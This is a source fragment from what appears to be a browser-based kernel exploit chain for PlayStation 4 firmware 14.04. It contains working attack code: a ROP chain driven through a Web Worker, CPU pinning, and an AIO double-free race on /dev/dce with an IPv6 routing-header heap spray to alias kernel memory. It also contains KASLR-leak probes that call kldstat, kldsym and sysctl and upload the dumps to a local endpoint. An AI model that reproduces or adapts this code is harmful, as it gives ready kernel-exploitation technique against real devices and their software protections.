      } catch (eBlobKv) {}
      finishUI(true, true);
      try { history.replaceState(null, "", "../recon/"); } catch (e) {}
      return;
    }

    if (params.get("afterglow") === "lapse14") {
      /* The real Lapse race, ported to 14.04. The sequential probe showed a
         completed id is cleared, so the bug is not "delete twice, always".
         It is the race: a worker thread calls aio_multi_delete on the last
         request of a 3-request multi-read; its fdrop() drops the last file
         reference and sleeps in soclose() on SO_LINGER. From this thread,
         poll the id and read TCP_INFO from the peer. If the id is still
         present while the close has gone through, suspend the worker and
         delete the same id again: the slot has not been NULLed yet, so the
         same aio_entry is freed a second time.

         The worker is a browser Worker with its own ROP chain, the same
         construction slopkit used on 11.00-12.02. No kernel offsets are
         touched in this run; the only question is whether 14.04 still has
         the bug and whether the worker handoff works on this WebKit. */
      const A = function (line) { mark("LAPSE14", line); };
      const hx = function (n) { return "0x" + (n >>> 0).toString(16); };
      const ab = function (n) {
        const b = new ArrayBuffer(n);
        keepAlive.push(b);
        return b;
      };
      const u8 = function (b) { return new Uint8Array(b); };
      const dv = function (b) { return new DataView(b); };
      const mk = function (b) { return bufAddr(b); };

      const MARK_START = 0x5747e100;
      const MARK_END = 0x5747e1ff;
      const S_START = 0x00, S_RET = 0x08, S_END = 0x10;
      const ATTEMPTS = 48;

      function makeRpc(worker) {
        let seq = 0;
        const pending = new Map();
        worker.onmessage = function (e) {
          const d = e.data || {};
          const slot = pending.get(d.id);
          if (!slot) return;
          pending.delete(d.id);
          clearTimeout(slot.timer);
          if (d.type === "err") slot.reject(new Error(String(d.value)));
          else slot.resolve(d.value);
        };
        worker.onerror = function (e) {
          mark("LAPSE14-WORKER-ERR",
            (e && e.message) ? e.message : String(e));
        };
        return function call(name) {
          const args = Array.prototype.slice.call(arguments, 1);
          return new Promise(function (resolve, reject) {
            const id = seq++;
            const timer = setTimeout(function () {
              pending.delete(id);
              reject(new Error("timeout waiting for " + name));
            }, 15000);
            pending.set(id, {
              resolve: resolve, reject: reject, timer: timer,
            });
            worker.postMessage({ id: id, name: name, args: args });
          });
        };
      }

      let worker = null;
      let rpc = null;
      let W = null;
      let won = false, alias = null;
      let savedPrio = null, savedMask = null;
      let prio = null, mask = null;

      try {
        A("start - worker race");
        const pid = sc(SYS.getpid).i32;
        A("main pid=" + pid);

        const need = [
          "close", "nanosleep",
          "sched_yield", "rtprio_thread", "thr_self",
          "thr_suspend_ucontext", "thr_resume_ucontext",
          "open", "aio_submit_cmd", "aio_multi_delete", "aio_multi_poll",
          "aio_multi_cancel", "aio_multi_wait",
        ].filter(function (k) { return !stubAddr.has(SYS[k]); });
        A("stubs " + (need.length ? "MISSING " + need.join(",") : "ok"));
        if (need.length) {
          state("lapse14: missing syscall stub", "fail");
          finishUI(false);
          return;
        }

        worker = new Worker("rpc_worker.js");
        rpc = makeRpc(worker);
        A("worker ping=" + (await rpc("ping")));
        const markerArr = await rpc("init", 0xc0de4e01, 0x4eecafe0);
        keepAlive.push(markerArr);
        const D = mk(markerArr.buffer);
        const m0 = dv(markerArr.buffer).getUint32(0, true);
        const m1 = dv(markerArr.buffer).getUint32(4, true);
        A("marker at " + D + " v=" + hx(m0) + "/" + hx(m1));
        if (m0 !== 0xc0de4e01 || m1 !== 0x4eecafe0) {
          state("lapse14: transfer did not preserve store", "fail");
          finishUI(false);
          return;
        }

        const ptrish = function (v) {
          return v && v.hi > 0 && v.hi < 0x10000 && (v.low & 7) === 0;
        };
        const storage = p.read8(D.add32(0x10));
        const markerCell = ptrish(storage) ? p.read8(storage.add32(8)) : null;
        if (!ptrish(markerCell)) {
          A("walk stop storage=" + storage + " cell=" + markerCell);
          state("lapse14: worker walk failed", "fail");
          finishUI(false);
          return;
        }
        const butterfly = p.read8(markerCell.add32(8));
        if (!ptrish(butterfly)) {
          A("walk stop butterfly=" + butterfly);
          state("lapse14: worker butterfly invalid", "fail");
          finishUI(false);
          return;
        }
        let wMaster = null, wVictim = null, wLeak = null;
        for (let k = 1; k <= 8; k++) {
          const val = p.read8(butterfly.sub32(8 * k));
          if (!ptrish(val)) continue;
          const inl = p.read8(val.add32(0x10));
          const len = p.read4(val.add32(0x18)) >>> 0;
          if (inl.hi === 0 && inl.low === 2) { if (!wLeak) wLeak = val; }
          else if (inl.hi > 0 && len === 6) { if (!wMaster) wMaster = val; }
          else if (inl.hi > 0 && len === 0x30) { if (!wVictim) wVictim = val; }
        }
        A("walk leak=" + wLeak + " master=" + wMaster + " victim=" + wVictim);
        if (!(wMaster && wVictim && wLeak)) {
          try {
            const dump = [];
            for (let k = 1; k <= 12; k++) {
              const v = p.read8(butterfly.sub32(8 * k));
              if (!ptrish(v)) { dump.push(k + ":-"); continue; }
              const inl = p.read8(v.add32(0x10));
              const len = p.read4(v.add32(0x18)) >>> 0;
              dump.push(k + ":" + hx(v.low) + "/" + hx(v.hi) +
                " inl=" + hx(inl.low) + "/" + hx(inl.hi) +
                " len=" + hx(len));
            }
            A("walk dump " + dump.join("  "));
          } catch (eD) {
            A("walk dump failed");
          }
          state("lapse14: worker objects not found", "fail");
          finishUI(false);
          return;
        }
        p.write8(wMaster.add32(0x10), wVictim);
        await rpc("setup", wLeak.low, wLeak.hi);
        await rpc("armPivot", G.G0.low, G.G0.hi);
        A("worker armed");

        W = makeCtx("worker");
        async function fireWorker(num, args) {
          layout(W, stubAddr.get(num), args);
          await rpc("fire", W.S.low, W.S.hi);
          return {
            lo: W.frameDv.getUint32(0, true),
            hi: W.frameDv.getUint32(4, true),
            i32: W.frameDv.getUint32(0, true) | 0,
          };
        }
        const wpid = (await fireWorker(SYS.getpid, [])).i32;
        A("worker pid=" + wpid + (wpid === pid ? " ok" : " MISMATCH"));

        function armWorkerWords(words, targetIdx) {
          const c = W;
          const insts = words.slice();
          insts.push(G.POP_RDI_RET);
          insts.push(c.F);
          insts.push(G.MOV_RDI_RAX_RET);
          insts.push(G.POP_RAX_RET);
          insts.push(JSVALUE_UNDEFINED);
          insts.push(G.LEAVE_RET);
          let at = 0x2000 - 8 * insts.length;
          if (at < 0x40) throw new Error("worker chain does not fit");
          if (((c.K.low + at + 8 * targetIdx) & 0xf) !== 0) at -= 8;
          const bytes = new Uint8Array(8 * insts.length);
          const bdv = new DataView(bytes.buffer);
          for (let i = 0; i < insts.length; i++) put(bdv, 8 * i, insts[i]);
          keepAlive.push(bytes, bdv);
          c.stackU8.fill(0);
          c.frameU8.fill(0);
          c.stackU8.set(bytes, at);
          put(c.pivotDv, off.pivot_view_sp, c.K.add32(at));
        }

        const ID64 = new int64(0xffffffff, 0xffffffff);
        prio = ab(4);
        mask = ab(16);
        const origMask = new Uint8Array(16);
        dv(prio).setUint16(0, 0xffff, true);
        dv(prio).setUint16(2, 0xffff, true);
        const lp = sc(SYS.rtprio_thread, 0, 0, mk(prio)).i32;
        savedPrio = new Uint8Array(4);
        savedPrio.set(u8(prio));
        dv(prio).setUint16(0, 2, true);
        dv(prio).setUint16(2, 0x100, true);
        u8(mask).fill(0);
        const pg = sc(SYS.cpuset_getaffinity, 3, 1, ID64, 16, mk(mask));
        if (pg === 0) {
          origMask.set(u8(mask));
          savedMask = new Uint8Array(origMask);
        }

        const mp = sc(SYS.rtprio_thread, 1, 0, mk(prio)).i32;
        const wp = (await fireWorker(SYS.rtprio_thread, [1, 0, mk(prio)])).i32;
        const maskLo = dv(mask).getUint32(0, true) >>> 0;
        let coreMain = -1, coreWorker = -1;
        for (let c = 0; c < 32; c++) {
          if (!(maskLo & (1 << c))) continue;
          if (coreWorker < 0) coreWorker = c;
          else if (coreMain < 0) coreMain = c;
        }
        if (coreMain < 0) coreMain = coreWorker;
        const mainMsk = ab(16), workerMsk = ab(16);
        u8(mainMsk).fill(0); u8(workerMsk).fill(0);
        dv(mainMsk).setUint32(0, (1 << (coreMain >= 0 ? coreMain : 0)) >>> 0, true);
        dv(workerMsk).setUint32(0, (1 << (coreWorker >= 0 ? coreWorker : 0)) >>> 0, true);
        const ma = sc(SYS.cpuset_setaffinity, 3, 1, ID64, 16, mk(mainMsk)).i32;
        const wa = (await fireWorker(SYS.cpuset_setaffinity,
          [3, 1, ID64, 16, mk(workerMsk)])).i32;
        A("pin core=" + coreMain + "/" + coreWorker + " rtprio lookup=" + lp + " main=" + mp +
          " worker=" + wp + " affinity main=" + ma + " worker=" + wa);

        const tidBuf = ab(8), myTidBuf = ab(8);
        u8(tidBuf).fill(0);
        u8(myTidBuf).fill(0);
        await fireWorker(SYS.thr_self, [mk(tidBuf)]);
        sc(SYS.thr_self, mk(myTidBuf));
        const wTid = dv(tidBuf).getUint32(0, true);
        const myTid = dv(myTidBuf).getUint32(0, true);
        A("tid worker=" + hx(wTid) + " main=" + hx(myTid) +
          (wTid && wTid !== myTid ? " split" : " BAD"));
        if (!wTid || wTid === myTid) {
          state("lapse14: no worker tid", "fail");
          finishUI(false);
          return;
        }

        /* AIO-close + IPv6 rthdr spray hybrid.
           submit AIO to /dev/dce → delete (EBUSY: entry marked, not freed)
           → close (device teardown frees the AIO entry, first free)
           → poll (AIO subsystem finds deleted+completed entry, frees again
             = second free → double free in zone-128)
           → spray IPv6 rthdr to reclaim both instances → two sockets
           alias the same kernel memory.
           Strategy A (even): close → spray → poll → check corruption
           Strategy B (odd):  close → poll → spray → check alias */
        const rthdr = ab(0x100), leak = ab(0x100), leakLen = ab(4);

        const v6 = [];
        for (let i = 0; i < 128; i++) {
          const s = sc(SYS.socket, 28, 2, 0).i32;
          if (s < 0) break;
          v6.push(s);
        }
        A("v6 sockets=" + v6.length);
        const nAddr = Math.floor((0x80 - 8) / 16);
        u8(rthdr).fill(0);
        dv(rthdr).setUint8(0, 0);
        dv(rthdr).setUint8(1, nAddr * 2);
        dv(rthdr).setUint8(2, 0);
        dv(rthdr).setUint8(3, nAddr);
        const rthdrLen = 8 + 16 * nAddr;
        A("rthdr len=0x" + rthdrLen.toString(16));

        const dcePath = ab(10);
        const dceStr = "/dev/dce";
        for (let ci = 0; ci < dceStr.length; ci++)
          u8(dcePath)[ci] = dceStr.charCodeAt(ci);
        u8(dcePath)[dceStr.length] = 0;

        const aioReq = ab(40);
        const submitStat = ab(4), deleteStat = ab(4), pollStat = ab(4);

        const readAlias = function () {
          for (let j = 0; j < v6.length; j++) {
            dv(leakLen).setInt32(0, 0x100, true);
            if (sc(SYS.getsockopt, v6[j], 41, 51, mk(leak),
              mk(leakLen)).i32 === -1) continue;
            const m = dv(leak).getUint32(4, true);
            if (m !== j && m < v6.length) return { a: j, b: m };
          }
          return null;
        };

        let raceHits = 0;
        for (let it = 0; it < ATTEMPTS && !won; it++) {
          const dce = sc(SYS.open, mk(dcePath), 2, 0).i32;
          if (dce < 0) { A("att" + it + " dce=" + dce); continue; }

          u8(aioReq).fill(0);
          dv(aioReq).setInt32(32, dce, true);
          u8(submitStat).fill(0);
          const sRv = sc(SYS.aio_submit_cmd, 4097, mk(aioReq), 1, 3,
            mk(submitStat)).i32;
          if (sRv !== 0) {
            A("att" + it + " submit=" + sRv);
            sc(SYS.close, dce);
            continue;
          }
          const aioId = dv(submitStat).getUint32(0, true);

          u8(deleteStat).fill(0);
          sc(SYS.aio_multi_delete, mk(submitStat), 1, mk(deleteStat));
          const delSt = dv(deleteStat).getInt32(0, true);

          sc(SYS.close, dce);
          raceHits++;

          /* Three triggers that walk the per-process AIO list (not
             the hash table poll uses).  Any of them may free the
             dangling entry a second time → double-free in zone-128. */
          const trigStat = ab(4);
          const trig = it % 3;

          if (trig === 0) {
            u8(trigStat).fill(0);
            sc(SYS.aio_multi_cancel, mk(submitStat), 1, mk(trigStat));
          } else if (trig === 1) {
            u8(trigStat).fill(0);
            const waitTs = ab(16);
            u8(waitTs).fill(0);
            sc(SYS.aio_multi_wait, mk(submitStat), 1, mk(trigStat),
              mk(waitTs));
          } else {
            u8(trigStat).fill(0);
            sc(SYS.aio_multi_delete, mk(submitStat), 1, mk(trigStat));
          }
          const trigV = dv(trigStat).getInt32(0, true);

          for (let k = 0; k < v6.length; k++) {
            dv(rthdr).setUint32(4, 0xDF000000 | k, true);
            sc(SYS.setsockopt, v6[k], 41, 51, mk(rthdr), rthdrLen);
          }

          alias = readAlias();
          if (alias) {
            won = true;
            A("ALIAS fds " + alias.a + "/" + alias.b +
              " trig=" + trig + " id=" + aioId + " del=0x" +
              (delSt >>> 0).toString(16) + " trigV=0x" +
              (trigV >>> 0).toString(16));
          } else {
            A("att" + it + " t" + trig + " id=" + aioId + " del=0x" +
              (delSt >>> 0).toString(16) + " trigV=0x" +
              (trigV >>> 0).toString(16) + " no-alias");
          }

          if (!won) {
            for (let k = 0; k < v6.length; k++) {
              dv(rthdr).setUint32(4, k, true);
              sc(SYS.setsockopt, v6[k], 41, 51, mk(rthdr), rthdrLen);
            }
          }
        }

        A("done raceHits=" + raceHits + " won=" + won +
          " alias=" + (alias ? alias.a + "/" + alias.b : "none"));
        state(won
          ? "lapse14: KERNEL-HIT - power off"
          : "lapse14: no hit after " + raceHits + " attempts",
          won ? "ok" : "fail");
      } catch (eL) {
        mark("LAPSE14-FAIL", eL && eL.message ? eL.message : String(eL));
        state("lapse14 FAIL", "fail");
      } finally {
        try {
          if (savedMask && mask) {
            u8(mask).set(savedMask);
            sc(SYS.cpuset_setaffinity, 3, 1,
              new int64(0xffffffff, 0xffffffff), 16, mk(mask));
          }
          if (savedPrio && prio) {
            u8(prio).set(savedPrio);
            sc(SYS.rtprio_thread, 1, 0, mk(prio));
          }
        } catch (eR) {}
      }
      finishUI(true, true);
      try { history.replaceState(null, "", "../recon/"); } catch (e) {}
      return;
    }

    if (params.get("afterglow") === "aio14") {
      /* AIO/DCE race probe — "prolapse" vulnerability test for 14.04.
         Opens /dev/dce N times, submits AIO commands on those fds, then
         immediately deletes the AIO IDs before DMA completion. Reports
         all return values and timing for analysis. Read-only probe:
         no kernel writes, no patches. */
      const A = function (line) { mark("AIO14", line); };
      const rb = function (n) {
        const b = new ArrayBuffer(n);
        keepAlive.push(b);
        return b;
      };
      const putU32 = function (buf, off, val) {
        new DataView(buf).setUint32(off, val, true);
      };
      const putI32 = function (buf, off, val) {
        new DataView(buf).setInt32(off, val, true);
      };
      const getU32 = function (buf, off) {
        return new DataView(buf).getUint32(off, true);
      };
      const getI32 = function (buf, off) {
        return new DataView(buf).getInt32(off, true);
      };
      const qs = function (lo, hi) {
        return "0x" + (hi >>> 0).toString(16).padStart(8, "0") +
          (lo >>> 0).toString(16).padStart(8, "0");
      };

      try {
        A("start minimal");

        /* open one /dev/dce fd — sc() reuses chain, no alloc */
        const dcePath = rb(10);
        var dceU8 = new Uint8Array(dcePath);
        var dceStr = "/dev/dce";
        for (var ci = 0; ci < dceStr.length; ci++)
          dceU8[ci] = dceStr.charCodeAt(ci) & 0xff;
        dceU8[dceStr.length] = 0;

        const dceFd = sc(SYS.open, bufAddr(dcePath), 2, 0).i32;
        A("dce fd=" + dceFd + (dceFd < 0 ? " errno=" + errno() : ""));
        if (dceFd < 0) {
          mark("AIO14-FAIL", "dce open errno=" + errno());
          state("AIO14: /dev/dce open failed", "fail");
          finishUI(false);
          return;
        }

        /* AIO req: 1 entry × 40 bytes, fd at offset 32 */
        const reqBuf = rb(40);
        putI32(reqBuf, 32, dceFd);
        const submitStat = rb(4);
        const deleteStat = rb(4);

        /* submit — syscallRaw for AIO (no stub in table) */
        new Uint8Array(submitStat).fill(0);
        const sRv = sc(SYS.aio_submit_cmd, 4097, bufAddr(reqBuf), 1, 3,
          bufAddr(submitStat)).i32;
        const aioId = getU32(submitStat, 0);
        A("submit rv=" + sRv + " id=" + aioId +
          (sRv !== 0 ? " errno=" + errno() : ""));

        /* immediately delete — the race window */
        new Uint8Array(deleteStat).fill(0);
        const dRv = sc(SYS.aio_multi_delete, bufAddr(submitStat), 1,
          bufAddr(deleteStat)).i32;
        const dSt = getI32(deleteStat, 0);
        A("delete rv=" + dRv + " status=" + dSt +
          (dRv !== 0 ? " errno=" + errno() : ""));

        /* close dce fd */
        sc(SYS.close, dceFd);

        A("done submit=" + (sRv === 0 ? "OK" : "FAIL") +
          " delete=" + (dRv === 0 ? "OK" : "FAIL") +
          " deleteStatus=" + dSt);
        state("AIO14 probe done — submit=" + (sRv === 0 ? "OK" : "FAIL") +
          " delete=" + (dRv === 0 ? "OK" : "FAIL"), "ok");
      } catch (eAio) {
        mark("AIO14-FAIL", eAio && eAio.message ? eAio.message : String(eAio));
        state("AIO14 probe FAIL", "fail");
      }
      finishUI(true);
      try { history.replaceState(null, "", "../recon/"); } catch (e) {}
      return;
    }

    if (params.get("afterglow") === "routeprobe") {
      /* Read-only KASLR probe. The raw NET_RT_IFLIST dump runs first, before
         any optional device open, so a closed path still leaves the route
         records on the host. wash=auto runs the 14.00 Hx1400 AIO
         submit/cancel loop only when the raw dump returned records; wash=1
         forces it. The loop sizes are URL-tunable and start small. No kernel
         write is performed in either mode. */
      const wantWash = params.get("wash") === "1";
      const rb = function (n) {
        const b = new ArrayBuffer(n);
        keepAlive.push(b);
        return b;
      };
      const qs = function (lo, hi) {
        return "0x" + (hi >>> 0).toString(16).padStart(8, "0") +
          (lo >>> 0).toString(16).padStart(8, "0");
      };
      const K = function (line) { mark("KFIND", line); };
      const D = function (line) { mark("KFIND-DETAIL", line); };
      const lenB = rb(8);
      const ldv = new DataView(lenB);
      let routeSaw = false;
      const sysctlCall2 = function (mib, mibLen, out, cap) {
        ldv.setUint32(0, cap, true);
        ldv.setUint32(4, 0, true);
        let rv = -999, en = -999;
        try {
          rv = sc(SYS.sysctl, bufAddr(mib), mibLen,
            out ? bufAddr(out) : 0, bufAddr(lenB), 0, 0).i32;
          if (rv !== 0) {
            try { en = errno(); } catch (eEn) { en = -998; }
          } else {
            en = 0;
          }
        } catch (eSc) { rv = -997; }
        const used = Math.min(ldv.getUint32(0, true), cap);
        return { rv: rv, used: used, errno: en };
      };
      const route = async function (label) {
        const fams = [0, 28, 2];
        for (let fi = 0; fi < fams.length; fi++) {
          const fam = fams[fi];
          const mib = rb(32);
          const mdv = new DataView(mib);
          const vals = [4, 17, 0, fam, 1, 0];
          for (let i = 0; i < vals.length; i++)
            mdv.setInt32(i * 4, vals[i], true);
          let cap = 0x20000;
          let out = rb(cap);
          let r = sysctlCall2(mib, 6, out, cap);
          if (r.rv !== 0 && r.used > cap && r.used < 0x1800000) {
            cap = r.used + 0x1000;
            out = rb(cap);
            r = sysctlCall2(mib, 6, out, cap);
          }
          K("route " + label + " fam=" + fam + " rv=" + r.rv +
            " errno=" + r.errno + " used=" + r.used);
          if (r.rv !== 0 || r.used < 16) continue;
          routeSaw = true;
          const dv = new DataView(out);
          let hex = "";
          const dn = Math.min(192, r.used);
          for (let i = 0; i < dn; i++)
            hex += dv.getUint8(i).toString(16).padStart(2, "0");
          D("route-dump " + label + " fam=" + fam + " " + hex);
          let hits = 0, recs = 0;
          for (let off = 0; off + 8 <= r.used; off += 8) {
            const lo = dv.getUint32(off, true);
            const hi = dv.getUint32(off + 4, true);
            /* The route dump also carries sign-extended 32-bit counters
               (0xffffffffffffff0c and friends). Those are canonical-looking
               but never kernel text. PS4 text/data lives in the
               0xffffffff8xxxxxxx..0xffffffffcxxxxxxx window, so require a
               high half of exactly 0xffffffff and a text-range low half. */
            const textish = hi === 0xffffffff &&
              lo >= 0x80000000 && lo < 0xe0000000;
            if (textish) {
              hits++;
              if (hits <= 48)
                K("LEAK route " + label + " fam=" + fam +
                  " +0x" + off.toString(16) + "=" + qs(lo, hi));
            }
          }
          let off = 0;
          while (off + 16 <= r.used) {
            const rl = dv.getUint16(off, true);
            if (rl < 16 || off + rl > r.used) break;
            const type = dv.getUint8(off + 3);
            recs++;
            if (recs <= 12)
              D("route-rec " + label + " fam=" + fam +
                " off=0x" + off.toString(16) + " type=" + type +
                " len=" + rl);
            if (type === 4 && rl >= 40) {
              const lo = dv.getUint32(off + 32, true);
              const hi = dv.getUint32(off + 36, true);
              const line = "route-rec4 " + label + " fam=" + fam +
                " off=0x" + off.toString(16) + " q32=" + qs(lo, hi);
              if (hi >= 0xffff8000) K(line); else D(line);
            }
            off += rl;
          }
          K("route " + label + " fam=" + fam + " records=" + recs +
            " qwords=" + hits);
          try {
            await fetch("/api/finder/blob?name=ps4-1404-route-" +
              label + "-" + fam,
              { method: "POST", body: new Uint8Array(out, 0, r.used),
                cache: "no-store" });
          } catch (eBlob) {}
        }
      };
      try {
        K("routeprobe start pid=" + sc(SYS.getpid).i32 +
          " uid=" + sc(SYS.getuid).i32 +
          " ppid=" + sc(SYS.getppid).i32);
        K("params wash=" + (params.get("wash") || "") +
          " fam=" + (params.get("fam") || "") +
          " rounds=" + (params.get("hxrounds") || "") +
          " segments=" + (params.get("hxsegments") || "") +
          " iter=" + (params.get("hxiter") || ""));
        /* Resolve the stubs this page needs beyond the proven 24: open, the
           kld family (a direct kernel module address leak if the sandbox
           allows it) and the indirect syscall entry. One pass over the
           libkernel stub page costs nothing and a miss is logged, not
           fired. */
        const wanted = [0, 5, 62, 307, 308, 337]
          .filter((n) => !stubAddr.has(n));
        const wantedSet = new Set(wanted);
        /* 0x40000 is the window the WebKit stage already proved safe on
           14.04; the open stub landed at +0x23960. Reading past the module
           would fault the WebProcess, so do not widen this scan. */
        for (let o = 0; o < 0x40000 && wantedSet.size; o += 16) {
          const v = p.read8(libkernelBase.add32(o));
          if ((v.low & 0x00ffffff) !== 0xc0c748 || v.hi >>> 24 !== 0x49)
            continue;
          const n = ((v.low >>> 24) |
            ((v.hi & 0x00ffffff) << 8)) >>> 0;
          if (!wantedSet.has(n)) continue;
          stubAddr.set(n, libkernelBase.add32(o));
          wantedSet.delete(n);
        }
        const openStub = stubAddr.get(5) || null;
        K("stubs open=" + (openStub ? "yes" : "no") +
          " kldnext=" + (stubAddr.has(307) ? "yes" : "no") +
          " kldstat=" + (stubAddr.has(308) ? "yes" : "no") +
          " kldsym=" + (stubAddr.has(337) ? "yes" : "no") +
          " syscall0=" + (stubAddr.has(0) ? "yes" : "no"));

        const rawSys = function (num, ...a) {
          if (stubAddr.has(num)) return sc(num, ...a);
          if (stubAddr.has(0)) return sc(0, num, ...a);
          return null;
        };

        /* The kernel linker syscalls are read-only and are numbered
           307/308/337 in the 14.02 sysent table (file 0xc78fc8, stride
           24; 272 is getdents and 299 is obs_{...}). kldstat writes the
           module load address into kld_file_stat, which is the KASLR base
           if the kernel linker file is visible. Nothing is patched. */
        const kldstatB = rb(0x800);
        const kldstatDv = new DataView(kldstatB);
        let kldKernelBase = null;
        const kldOne = function (id, src) {
          new Uint8Array(kldstatB).fill(0);
          let rv = -999, en = -999;
          try {
            const r = rawSys(308, id, bufAddr(kldstatB));
            if (!r) {
              K("kldstat " + src + " id=" + id + " no-stub");
              return -1;
            }
            rv = r.i32;
            if (rv < 0) { try { en = errno(); } catch (eEn) { en = -998; } }
          } catch (eKld) { rv = -997; }
          if (rv === 0) {
            const ver = kldstatDv.getUint32(0, true);
            const sid = kldstatDv.getInt32(4, true);
            let name = "";
            for (let i = 8; i < 8 + 200; i++) {
              const ch = kldstatDv.getUint8(i);
              if (!ch) break;
              name += String.fromCharCode(ch);
            }
            const aLo = kldstatDv.getUint32(0x408, true);
            const aHi = kldstatDv.getUint32(0x40c, true);
            const szLo = kldstatDv.getUint32(0x410, true);
            const szHi = kldstatDv.getUint32(0x414, true);
            const refs = kldstatDv.getInt32(0x418, true);
            K("kldstat " + src + " id=" + id + " ver=" + ver +
              " sid=" + sid + " name=" + name +
              " addr=" + qs(aLo, aHi) +
              " size=" + qs(szLo, szHi) + " refs=" + refs);
            if (aHi === 0xffffffff && aLo >= 0x80000000 && aLo < 0xe0000000) {
              K("KBASE-CAND kldstat " + name + " = " + qs(aLo, aHi));
              if (name === "kernel" && !kldKernelBase)
                kldKernelBase = qs(aLo, aHi);
            }
          } else {
            K("kldstat " + src + " id=" + id + " rv=" + rv +
              " errno=" + en);
          }
          return rv;
        };
        let kbaseHint = null;
        try {
          if (stubAddr.has(308) || stubAddr.has(0)) {
            const gr = rawSys(20);
            if (gr) K("raw getpid indirect=" + gr.i32);
            let id = -1;
            if (stubAddr.has(307) || stubAddr.has(0)) {
              const nr = rawSys(307, 0);
              if (nr) id = nr.i32;
              let en = 0;
              if (id < 0) { try { en = errno(); } catch (eNext) {} }
              K("kldnext 0 -> " + id + (id < 0 ? " errno=" + en : ""));
            }
            for (let n = 0; n < 32 && id > 0; n++) {
              kldOne(id, "next");
              let nid = -1;
              try {
                const nr2 = rawSys(307, id);
                if (nr2) nid = nr2.i32;
              } catch (eNext2) {}
              if (nid <= 0 || nid === id) break;
              id = nid;
            }
            for (let id2 = 1; id2 <= 8; id2++) kldOne(id2, "direct");
          }
        } catch (eKldAll) {
          K("kld probe threw " + ((eKldAll && eKldAll.message) || eKldAll));
        }

        /* kldsym only resolves module symbols; the kernel is normally
           stripped, but if it answers, a symbol value is a direct kernel
           address. */
        try {
          if (stubAddr.has(337) || stubAddr.has(0)) {
            const syms = ["prison0", "rootvnode", "sysent", "kernbase",
              "allproc", "proc0"];
            const sb = rb(0x100);
            const sbdv = new DataView(sb);
            const nb = rb(0x100);
            const nbu8 = new Uint8Array(nb);
            for (let fid = 0; fid <= 3; fid++) {
              for (let si = 0; si < syms.length; si++) {
                const nm = syms[si];
                nbu8.fill(0);
                for (let ci = 0; ci < nm.length; ci++)
                  nbu8[ci] = nm.charCodeAt(ci) & 0xff;
                new Uint8Array(sb).fill(0);
                sbdv.setInt32(0, 0x28, true);
                sbdv.setUint32(8, nm.length, true);
                sbdv.setUint32(12, 0, true);
                const np = bufAddr(nb);
                sbdv.setUint32(16, np.low >>> 0, true);
                sbdv.setUint32(20, np.hi >>> 0, true);
                let rv = -999, en = -999;
                try {
                  const r = rawSys(337, fid, 1, bufAddr(sb));
                  if (!r) break;
                  rv = r.i32;
                  if (rv < 0) { try { en = errno(); } catch (eSymEn) {} }
                } catch (eSym) { rv = -997; }
                const vLo = sbdv.getUint32(24, true);
                const vHi = sbdv.getUint32(28, true);
                K("kldsym fid=" + fid + " name=" + nm + " rv=" + rv +
                  (rv < 0 ? " errno=" + en : "") +
                  " value=" + qs(vLo, vHi));
                if (rv === 0 && vHi === 0xffffffff && vLo !== 0) {
                  K("KBASE-CAND kldsym " + nm + " = " + qs(vLo, vHi));
                  if (!kbaseHint) kbaseHint = qs(vLo, vHi);
                }
              }
            }
          }
        } catch (eSymAll) {
          K("kldsym probe threw " + ((eSymAll && eSymAll.message) || eSymAll));
        }

        await route("raw");
        const devs = ["/dev/dce", "/dev/gc", "/dev/rng", "/dev/apm",
          "/dev/apmctl", "/dev/console", "/dev/ptmx", "/dev/null"];
        for (let di = 0; openStub && di < devs.length; di++) {
          const path = devs[di];
          const nb = rb(path.length + 1);
          const u8 = new Uint8Array(nb);
          for (let i = 0; i < path.length; i++)
            u8[i] = path.charCodeAt(i) & 0xff;
          u8[path.length] = 0;
          let fd = -1, en = 0;
          try {
            fd = sc(5, bufAddr(nb), 2, 0).i32;
            if (fd < 0) en = errno();
          } catch (eDev) { en = -1; }
          K("dev " + path + " O_RDWR fd=" + fd +
            (fd < 0 ? " errno=" + en : ""));
          if (fd < 0) {
            try {
              const fd0 = sc(5, bufAddr(nb), 0, 0).i32;
              const en0 = fd0 < 0 ? errno() : 0;
              K("dev " + path + " O_RDONLY fd=" + fd0 +
                (fd0 < 0 ? " errno=" + en0 : ""));
              if (fd0 >= 0) sc(SYS.close, fd0);
            } catch (eDev0) {}
          } else {
            try { sc(SYS.close, fd); } catch (eClose) {}
          }
        }
        const doWash = (wantWash ||
          (params.get("wash") === "auto" && routeSaw)) &&
          !kldKernelBase;
        if (!doWash) {
          K("wash off - raw route only; routeSaw=" + routeSaw +
            " kldKernelBase=" + (kldKernelBase || "none") +
            " (rerun with wash=1 to force AIO)");
        } else {
          K("wash start - routeSaw=" + routeSaw);
          try {
            const hxmod = await import("./hx1400_port.js?v=route3");
            const hxctx = {
              sc: function () { return sc.apply(null, arguments); },
              p: p,
              bufAddr: bufAddr,
              keepAlive: keepAlive,
              stubAddr: stubAddr,
              libkernelBase: libkernelBase,
              callAddr: callAddr,
              errno: errno,
              params: params,
              mark: function (tag, detail) {
                const text = tag +
                  (detail === undefined || detail === ""
                    ? "" : "  " + String(detail));
                mark(tag, detail);
                if (/HX1400-(KBASE|LEAK|SYSCTL|PORT-FAIL|PORT-START|STAGE2|MILESTONE|LIMITS|PIN|AIO-CLEANUP)/.test(tag))
                  mark("KFIND", "HX " + text);
              },
            };
            K("hx port start - stage2 kbase discovery");
            const ok = await hxmod.runHx1400(hxctx);
            K("hx port done ok=" + ok);
          } catch (eHx) {
            K("hx port threw " + ((eHx && eHx.message) || eHx));
          }
          await route("washed");
        }
        state("route probe done - see log", "ok");
      } catch (eRoute) {
        K("routeprobe FAIL " + ((eRoute && eRoute.message) || eRoute));
      }
      finishUI(true);
      return;
    }

    if (params.get("afterglow") === "kldprobe") {
      /* Read-only kernel-address probe. libkernel_web exports no
         kldstat/kldsym stubs, but those syscalls still have numbers. The
         common tail of any exported stub (donor+7) is
         mov r10, rcx; syscall; ret, so a raw chain reaches 307/308/337
         without a synthesized stub and without RWX memory. The numbers
         come from the 14.02 sysent table at file 0xc78fc8, stride 24:
         307 kldnext, 308 kldstat, 337 kldsym. After the linker calls,
         sweep kern.* for boot text or a structure that still carries a
         kernel pointer. Nothing here writes kernel memory. */
      const rb = function (n) {
        const b = new ArrayBuffer(n);
        keepAlive.push(b);
        return b;
      };
      const qs = function (lo, hi) {
        return "0x" + (hi >>> 0).toString(16).padStart(8, "0") +
          (lo >>> 0).toString(16).padStart(8, "0");
      };
      const K = function (line) { mark("KLD14", line); };
      const kernelish = function (lo, hi) {
        return hi === 0xffffffff &&
